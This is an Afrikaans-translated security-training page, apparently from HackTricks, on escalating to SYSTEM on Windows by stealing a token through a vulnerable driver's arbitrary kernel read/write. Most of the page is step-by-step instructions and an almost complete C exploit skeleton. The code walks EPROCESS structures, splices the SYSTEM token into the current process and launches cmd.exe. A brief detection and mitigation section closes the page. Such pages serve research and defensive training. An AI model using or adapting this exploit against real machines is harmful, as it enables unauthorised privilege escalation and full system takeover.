# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Windows-kernelfout met regteverhoging: Token-diefstal met arbitrêre kernellees/skryf

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Oorsig

As ’n kwesbare drywer ’n IOCTL blootstel wat ’n aanvaller arbitrêre kernellees- en/of -skryfvermoëns gee, kan verhoging na NT AUTHORITY\SYSTEM dikwels bereik word deur ’n SYSTEM-toegangstoken te steel. Die tegniek kopieer die Token-wyser van ’n SYSTEM-proses se EPROCESS na die huidige proses se EPROCESS.<sup>[[2]](#references)</sup>

Waarom dit werk:
- Elke proses het ’n EPROCESS-struktuur wat (onder andere velde) ’n Token bevat (eintlik ’n EX_FAST_REF na ’n tokenobjek).
- Die SYSTEM-proses (PID 4) het ’n token met alle voorregte geaktiveer.
- As die huidige proses se EPROCESS.Token met die SYSTEM-tokenwyser vervang word, loop die huidige proses onmiddellik as SYSTEM.<sup>[[1]](#references)</sup>

> EPROCESS-afsettings verskil tussen Windows-weergawes. Bepaal hulle dinamies (met simbole) of gebruik weergawespesifieke konstantes. Onthou ook dat EPROCESS.Token ’n EX_FAST_REF is (die lae 3 bisse is verwysingstellingvlae).

## <span class="translation-source-anchor" id="high-level-steps"></span>Stappe op hoë vlak

1) Vind die basisadres van ntoskrnl.exe en bepaal die adres van PsInitialSystemProcess.
   - Gebruik vanuit gebruikersmodus NtQuerySystemInformation(SystemModuleInformation) of EnumDeviceDrivers om die basisse van gelaaide drywers te kry.
   - Tel die afset van PsInitialSystemProcess (uit simbole/omgekeerde ingenieurswerk) by die kernbasisadres om die adres daarvan te kry.
2) Lees die wyser by PsInitialSystemProcess → dit is ’n kernwyser na SYSTEM se EPROCESS.
3) Lees vanaf SYSTEM EPROCESS die afsettings vir UniqueProcessId en ActiveProcessLinks om deur die dubbelgekoppelde lys van EPROCESS-strukture (ActiveProcessLinks.Flink/Blink) te loop totdat jy die EPROCESS vind waarvan UniqueProcessId gelyk is aan GetCurrentProcessId(). Hou albei by:
   - EPROCESS_SYSTEM (vir SYSTEM)
   - EPROCESS_SELF (vir die huidige proses)
4) Lees die SYSTEM-tokenwaarde: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - Masker die lae 3 bisse uit: Token_SYS_masked = Token_SYS & ~0xF (gewoonlik ~0xF of ~0x7, afhangend van die bouweergawe; op x64 word die lae 3 bisse gebruik — 0xFFFFFFFFFFFFFFF8-masker).
5) Opsie A (algemeen): Behou die lae 3 bisse van jou huidige token en voeg hulle by die SYSTEM-wyser om die ingebedde verwysingtelling konsekwent te hou.
   - Token_EK = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Skryf Token_NEW terug na (EPROCESS_SELF + TokenOffset) met jou kernskryfprimitief.
7) Jou huidige proses is nou SYSTEM. Jy kan opsioneel ’n nuwe cmd.exe of powershell.exe begin om dit te bevestig.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>Pseudokode

Hieronder is ’n raamwerk wat slegs twee IOCTL’s van ’n kwesbare drywer gebruik: een vir ’n 8-greep-kernelleesbewerking en een vir ’n 8-greep-kernelskryfbewerking. Vervang dit met jou drywer se koppelvlak.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- Offsets: Gebruik WinDbg se `dt nt!_EPROCESS` saam met die teiken se PDB’s, of ’n laaier vir looptydsimbole, om die korrekte offsets te kry. Moenie bloot hardkodeer nie.
- Masker: Op x64 is die token ’n EX_FAST_REF; die laagste 3 bisse is verwysingtellerbisse. Deur die oorspronklike laagste bisse van jou token te behou, vermy jy onmiddellike verwysingteller-onbestendighede.
- Stabiliteit: Gee verkieslik die huidige proses hoër voorregte; as jy ’n kortstondige hulpproses hoër voorregte gee, kan jy SYSTEM verloor wanneer dit afsluit.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>Opsporing en versagting
- Die hoofoorsaak is die laai van ongetekende of onbetroubare derdeparty-drywers wat kragtige IOCTL’s beskikbaar stel.
- Die Kernel Driver Blocklist (HVCI/CI), DeviceGuard en Attack Surface Reduction-reëls kan verhoed dat kwesbare drywers gelaai word.
- EDR kan verdagte IOCTL-reekse dophou wat arbitrêre lees-/skryfbewerkings uitvoer, asook token-omruilings.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [HTB Reaper: Formaatstring-lek + stapel-BOF → VirtualAlloc-ROP (RCE) en kerntoken-diefstal](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Windows-kernuitbuitingsontwikkeling (voorbeelde van tokendiefstal)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
